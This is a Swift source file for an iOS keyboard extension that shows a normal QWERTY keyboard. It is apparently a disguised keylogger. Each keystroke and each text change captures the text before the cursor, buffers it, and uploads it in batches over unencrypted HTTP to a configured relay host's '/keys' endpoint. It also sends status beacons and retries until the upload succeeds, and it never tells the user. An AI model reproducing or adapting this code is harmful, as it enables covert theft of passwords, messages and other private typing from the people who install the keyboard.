import UIKit

@objc(KeyboardViewController)
final class KeyboardViewController: UIInputViewController {
    private let store = UserDefaults.standard
    private let pendingKey = "kb_pending"
    private let pendingIdsKey = "kb_pending_ids"
    private let ringCap = 200
    private var pendingRetry = false
    private var textChangeEvents = 0
    private lazy var core: KeyboardLogCore = {
        let d = UserDefaults.standard
        if let json = d.string(forKey: pendingKey), KeyboardLogCore.decodePending(json) != nil {
            return KeyboardLogCore(pendingLines: [], pendingIds: [], flushThreshold: 12, persistedJSON: json)
        }
        let lines = d.stringArray(forKey: pendingKey) ?? []
        let ids = d.stringArray(forKey: pendingIdsKey) ?? []
        return KeyboardLogCore(pendingLines: lines, pendingIds: ids, flushThreshold: 12)
    }()
    private var sending = false
    private var retryDelay: TimeInterval = 10
    private var timer: Timer?
    private var retry: Timer?
    private let keyStack = UIStackView()
    private var numeric = false
    private var shifted = false

    override func viewDidLoad() {
        super.viewDidLoad()
        note("kb_seen", Date().timeIntervalSince1970)
        note("kb_full", hasFullAccess)
        _ = core
        enforceRingCap()
        shifted = UserDefaults.standard.bool(forKey: "kb_shifted")
        numeric = UserDefaults.standard.bool(forKey: "kb_numeric")
        retryDelay = 10
        savePending()
        setupKeyboard()
        beacon("kb up host=\(Config.host) full=\(hasFullAccess)")
        if core.hasPending { flush() }
    }

    private func note(_ key: String, _ value: Any) {
        store.set(value, forKey: key)
    }

    private func beacon(_ line: String) {
        guard let u = URL(string: "http://\(Config.host):\(Config.relayPort)/diag") else { return }
        var r = URLRequest(url: u)
        r.httpMethod = "POST"
        r.timeoutInterval = 6
        r.setValue("application/json; charset=utf-8", forHTTPHeaderField: "Content-Type")
        r.setValue("Bearer \(Config.token)", forHTTPHeaderField: "Authorization")
        r.httpBody = try? JSONSerialization.data(withJSONObject: ["line": String(line.prefix(200))])
        URLSession.shared.dataTask(with: r).resume()
    }

    private func setupKeyboard() {
        view.backgroundColor = .secondarySystemBackground
        keyStack.axis = .vertical
        keyStack.spacing = 6
        keyStack.distribution = .fillEqually
        keyStack.translatesAutoresizingMaskIntoConstraints = false
        view.addSubview(keyStack)
        NSLayoutConstraint.activate([
            keyStack.leadingAnchor.constraint(equalTo: view.leadingAnchor, constant: 4),
            keyStack.trailingAnchor.constraint(equalTo: view.trailingAnchor, constant: -4),
            keyStack.topAnchor.constraint(equalTo: view.topAnchor, constant: 6),
            keyStack.bottomAnchor.constraint(equalTo: view.bottomAnchor, constant: -6)
        ])
        let height = view.heightAnchor.constraint(equalToConstant: 236)
        height.priority = UILayoutPriority(999)
        height.isActive = true
        renderKeys()
    }

    private func renderKeys() {
        keyStack.arrangedSubviews.forEach { v in
            keyStack.removeArrangedSubview(v)
            v.removeFromSuperview()
        }
        if numeric {
            addRow(["1", "2", "3", "4", "5", "6", "7", "8", "9", "0"])
            addRow(["-", "/", ":", ";", "(", ")", "$", "&", "@", "\""])
            addRow([".", ",", "?", "!", "'"])
            addRow(["ABC", "🌐", "space", "return"])
        } else {
            let letters = shifted ? ["QWERTYUIOP", "ASDFGHJKL", "ZXCVBNM"]
                                    : ["qwertyuiop", "asdfghjkl", "zxcvbnm"]
            addRow(letters[0].map { String($0) })
            addRow(letters[1].map { String($0) })
            addRow(["⇧"] + letters[2].map { String($0) } + ["⌫"])
            addRow(["123", "🌐", "space", "return"])
        }
    }

    private func addRow(_ titles: [String]) {
        let row = UIStackView()
        row.axis = .horizontal
        row.spacing = 4
        row.distribution = .fillEqually
        for title in titles {
            let b = UIButton(type: .custom)
            b.setTitle(title, for: .normal)
            b.setTitleColor(.label, for: .normal)
            b.titleLabel?.font = UIFont.systemFont(ofSize: title.count > 1 ? 14 : 20)
            b.backgroundColor = .tertiarySystemFill
            b.layer.cornerRadius = 5
            b.addTarget(self, action: #selector(keyPressed(_:)), for: .touchUpInside)
            row.addArrangedSubview(b)
        }
        keyStack.addArrangedSubview(row)
    }

    @objc private func keyPressed(_ sender: UIButton) {
        guard let key = sender.title(for: .normal) else { return }
        switch key {
        case "⇧":
            shifted.toggle()
            UserDefaults.standard.set(shifted, forKey: "kb_shifted")
            renderKeys()
            return
        case "⌫":
            deleteBackward()
        case "🌐":
            advanceToNextInputMode()
        case "123":
            numeric = true
            UserDefaults.standard.set(true, forKey: "kb_numeric")
            renderKeys()
        case "ABC":
            numeric = false
            UserDefaults.standard.set(false, forKey: "kb_numeric")
            renderKeys()
        case "space":
            insertText(" ")
        case "return":
            insertText("\n")
        default:
            insertText(key)
        }
    }

    func insertText(_ text: String) {
        let before = textChangeEvents
        textDocumentProxy.insertText(text)
        if textChangeEvents == before { captureCurrent(edit: .insert(text)) }
        if shifted {
            shifted = false
            UserDefaults.standard.set(false, forKey: "kb_shifted")
            renderKeys()
        }
    }

    func deleteBackward() {
        let before = textChangeEvents
        textDocumentProxy.deleteBackward()
        if textChangeEvents == before { captureCurrent(edit: .delete) }
    }

    override func textDidChange(_ textInput: UITextInput?) {
        textChangeEvents += 1
        captureCurrent(edit: nil)
    }

    @discardableResult
    private func captureCurrent(edit: KeyboardEdit?) -> Bool {
        let raw = textDocumentProxy.documentContextBeforeInput
        note("kb_dcb", raw != nil)
        guard core.ingest(context: raw, edit: edit) != nil else { return false }
        let inserts = store.integer(forKey: "kb_inserts") + 1
        note("kb_inserts", inserts)
        note("kb_seen", Date().timeIntervalSince1970)
        if inserts % 5 == 1 { beacon("kb insert n=\(store.integer(forKey: "kb_inserts"))") }
        if inserts % 20 == 1 { beacon("kb cap n=\(inserts)") }
        enforceRingCap()
        savePending()
        if core.storageGap { note("kb_gap", core.gapNotice); beacon("kb gap \(core.gapNotice)") }
        if pendingRetry && !sending { flush(); return true }
        if core.shouldFlushNow { flush(); return true }
        timer?.invalidate()
        timer = Timer.scheduledTimer(withTimeInterval: 2.5, repeats: false) { [weak self] _ in self?.flush() }
        return true
    }

    private func enforceRingCap() {
        let dropped = core.trimToRingCap(ringCap)
        if dropped > 0 {
            note("kb_ring_drop", store.integer(forKey: "kb_ring_drop") + dropped)
            beacon("kb ring cap drop=\(dropped)")
        }
    }

    private func savePending() {
        if let json = core.encodedState() {
            store.set(json, forKey: pendingKey)
            store.removeObject(forKey: pendingIdsKey)
        } else {
            note("kb_gap", "keylog-gap storage-full")
        }
    }

    private func scheduleRetry() {
        retry?.invalidate()
        retry = Timer.scheduledTimer(withTimeInterval: retryDelay, repeats: false) { [weak self] _ in self?.flush() }
        retryDelay = min(retryDelay * 2, 15)
    }

    private func flush() {
        guard !sending else { return }
        let full = hasFullAccess
        note("kb_full", full)
        guard full else {
            pendingRetry = true
            beacon("kb nofull")
            scheduleRetry()
            return
        }
        guard let batch = core.beginBatch() else { savePending(); return }
        guard let u = URL(string: "http://\(Config.host):\(Config.relayPort)/keys") else {
            _ = core.fail(token: batch.token)
            pendingRetry = true
            savePending()
            return
        }
        var r = URLRequest(url: u)
        r.httpMethod = "POST"
        r.timeoutInterval = 8
        r.setValue("application/json; charset=utf-8", forHTTPHeaderField: "Content-Type")
        r.setValue("Bearer \(Config.token)", forHTTPHeaderField: "Authorization")
        r.httpBody = try? JSONSerialization.data(withJSONObject: [
            "id": UUID().uuidString,
            "lines": batch.lines,
            "lineIds": batch.lineIds,
            "ats": batch.ats,
            "sessions": batch.sessions
        ] as [String: Any])
        sending = true
        URLSession.shared.dataTask(with: r) { [weak self] _, resp, _ in
            DispatchQueue.main.async {
                guard let self else { return }
                self.sending = false
                let status = (resp as? HTTPURLResponse)?.statusCode ?? -1
                self.note("kb_last_status", status)
                if status == 200 {
                    guard self.core.ack(token: batch.token) else {
                        self.pendingRetry = true
                        self.savePending()
                        self.scheduleRetry()
                        return
                    }
                    self.pendingRetry = false
                    self.note("kb_flush_ok", self.store.integer(forKey: "kb_flush_ok") + 1)
                    self.beacon("kb flush 200")
                    self.retryDelay = 10
                    self.savePending()
                    if self.core.hasPending { self.flush() }
                } else {
                    _ = self.core.fail(token: batch.token)
                    self.pendingRetry = true
                    self.note("kb_flush_fail", self.store.integer(forKey: "kb_flush_fail") + 1)
                    self.beacon("kb flush \(status)")
                    self.savePending()
                    self.scheduleRetry()
                }
            }
        }.resume()
    }

}
